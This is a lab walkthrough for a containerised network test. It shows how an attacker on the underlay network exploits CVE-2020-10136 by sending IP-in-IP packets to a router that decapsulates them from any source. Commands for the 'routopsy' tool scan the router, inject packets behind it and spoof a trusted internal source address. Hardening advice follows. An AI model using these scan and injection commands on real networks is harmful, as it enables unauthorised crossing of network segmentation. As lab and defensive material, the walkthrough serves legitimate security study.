# IP-in-IP tunnel-injection walkthrough

Prove that an IP-in-IP tunnel endpoint decapsulates **unvalidated** IP-in-IP and
routes the inner packet into the network behind it (CVE-2020-10136, part of
CERT/CC VU#199397), from a host that is **not** the tunnel peer. This is the
IP-in-IP sibling of the GRE lab — the same decapsulate-and-route flaw, with no
GRE header or key on the wire.

## Topology

```
  site A behind r1                         site B behind r2 (victim)
   hostA 10.10.10.11                         hostB 10.20.20.11
      |                                          |
     r1 (FRR) --- underlay 172.31.31.0/24 --- r2 (FRR)
      |       IP-in-IP tun0 10.0.0.1 <-> .2        |
      |             OSPF over the tunnel           |
      +------------------ sw (L2) -----------------+
                           |
                     attacker 172.31.31.66  (on the underlay, not the peer)
```

`r1` and `r2` are a legitimate site-to-site pair: an IP-in-IP tunnel (`tun0`) over
the `172.31.31.0/24` underlay, OSPF riding the tunnel so the two sites reach each
other. The attacker sits on the underlay but is **not** `r1` — it has no tunnel.

The vulnerability is on `r2`: like the devices in CVE-2020-10136 it has the
catch-all `tunl0` fallback up and forwarding on, so it decapsulates IP-in-IP from
**any** source (not just its peer `r1`) and routes the inner packet onward.

## Run it

```bash
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh          # loads the host ipip module, deploys the lab
```

Baseline — the legitimate tunnel works:

```bash
sudo docker exec clab-routopsyipip-r1 vtysh -c 'show ip ospf neighbor'   # 2.2.2.2 Full
sudo docker exec clab-routopsyipip-hostA ping -c2 10.20.20.11            # A -> B over the tunnel
```

## Scan — does r2 decapsulate unvalidated IP-in-IP?

```bash
sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-scan 172.31.31.2 --interface eth1 --ipip-overlay 10.20.20.0/24 --scan-timeout 3
```

The attacker wraps an ICMP echo in an outer IPv4 header (proto 4) to `r2`, with the
**inner source set to its own address** and the inner destination a host in site B.
If `r2` decapsulates and routes, the echo reply comes back to the attacker
**un-encapsulated** — the proof:

```
[+]172.31.31.2 decapsulated our IP-in-IP - 10.20.20.1 replied

[+]172.31.31.2 decapsulates unvalidated IP-in-IP (CVE-2020-10136):
    inner target 10.20.20.1 -> 10.20.20.1 answered
    => you can inject inner packets into the network behind 172.31.31.2.
```

`--ipip-overlay` probes the likely hosts (`.1`/`.254`) of the subnet behind the
endpoint. With zero knowledge you can omit it — Routopsy then probes the endpoint
IP itself — or point `--ipip-inner-target` at a single internal IP.

## Inject into the far network (`--ipip-inject`)

Because `r2` decapsulates from a non-peer source, the attacker can inject any inner
packet into site B. With your own address as the inner source it round-trips — a
live foothold you can confirm with `--ipip-listen`:

```bash
sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-inject 172.31.31.2 --interface eth1 \
           --ipip-inner-target 10.20.20.11 --ipip-count 3 --ipip-listen 3
# [+]Live foothold: 10.20.20.11 replied (3 reply/replies) -> 172.31.31.2
#    decapsulates and routes your traffic inward.
```

With `--ipip-spoof-src` you forge a **trusted internal** source — the packet appears
inside site B to originate from a host the segment trusts (one-way; replies route
to the forged address, not to you):

```bash
# Watch inside site B:
sudo docker exec clab-routopsyipip-hostB tcpdump -ni eth1 icmp &

sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-inject 172.31.31.2 --interface eth1 \
           --ipip-inner-target 10.20.20.11 --ipip-spoof-src 10.0.0.9
```

hostB — inside a segment the attacker cannot route to — logs
`10.0.0.9 > 10.20.20.11: ICMP echo request`. Segmentation crossed with a crafted
frame, sourced from a spoofed internal address.

```bash
./destroy.sh
```

## Next phases

The routing follow-through (a kernel IP-in-IP netdev so routopsy's BGP engine peers
over the decap) lands next, mirroring `--gre-connect`. 6in4/SIT (IP protocol 41,
inner IPv6, CVE-2025-23018) is the IPv6-inner member of the same family.

## Preconditions (why a real endpoint may resist)

- You need IP reachability to the endpoint's IP-in-IP address.
- The endpoint must decapsulate without validating the tunnel source — the
  CVE-2020-10136 behaviour. A strict point-to-point tunnel bound to a specific
  `remote` peer rejects a third-party source; the permissive/fallback
  configurations (and many hardware implementations) do not.

## Hardening

- Bind IP-in-IP tunnels to a specific peer and **drop IP-in-IP from any other
  source** (per-tunnel source checks; disable the catch-all `tunl0` fallback).
- Filter IP protocol 4 at the perimeter to only the known tunnel peers.
- Prefer authenticated/encrypted tunnels (IPsec) over bare IP-in-IP.
- Enable reverse-path filtering so spoofed inner sources are dropped.

> Only probe and inject into endpoints you are authorised to test.
